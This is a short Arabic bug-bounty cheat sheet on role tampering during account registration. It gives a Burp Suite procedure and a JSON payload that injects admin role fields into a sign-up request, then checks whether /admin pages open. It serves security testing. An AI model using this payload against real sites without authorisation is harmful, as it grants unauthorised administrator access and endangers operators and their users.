# 👑 التسجيل بحساب مسؤول عبر تلاعب المعاملات (Role Tampering in Registration)

> **المرحلة**: 03.1 | **الخطورة**: Critical | **متوسط المكافأة**: $2,500 - $7,000

---

## ⚡ فحص سريع في 60 ثانية (Burp Suite)
1. افتح صفحة إنشاء الحساب وسجل بحساب جديد.
2. اعترض الطلب في **Burp Suite Proxy**.
3. أضف حقول الصلاحيات داخل كائن JSON أو كمعاملات POST:
```json
{
  "username": "hacker",
  "email": "hacker@test.com",
  "password": "Password123!",
  "role": "admin",
  "is_admin": true,
  "isAdmin": 1,
  "user_type": "administrator",
  "account_type": "superadmin",
  "permissions": ["*"]
}
```
4. أرسل الطلب، وسجل دخولك بالحساب الجديد.
5. حاول زيارة لوحة التحكم `/admin` أو `/api/admin/dashboard`. إذا فتحت معك، فالثغرة مؤكدة!
